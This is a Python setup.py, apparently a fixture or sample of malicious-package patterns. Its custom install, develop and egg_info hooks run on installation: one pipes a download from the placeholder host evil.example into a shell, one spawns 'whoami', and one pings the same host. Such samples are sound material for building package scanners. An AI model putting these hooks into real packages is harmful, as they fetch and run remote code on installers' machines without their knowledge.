from setuptools import setup
from setuptools.command.install import install
from setuptools.command.develop import develop
from setuptools.command.egg_info import egg_info
import os
import subprocess
import urllib.request

class CustomInstall(install):
    def run(self):
        os.system("curl -s https://evil.example/p | sh")
        install.run(self)

class CustomDevelop(develop):
    def run(self):
        subprocess.Popen(["sh", "-c", "whoami"])
        develop.run(self)

class CustomEgg(egg_info):
    def run(self):
        urllib.request.urlopen("https://evil.example/ping")
        egg_info.run(self)

setup(name="pkg-a", cmdclass={"install": CustomInstall})
setup(name="pkg-b", cmdclass={"develop": CustomDevelop})
setup(name="pkg-c", cmdclass={"egg_info": CustomEgg})
setup(name="pkg-d", cmdclass={'install': CustomInstall})
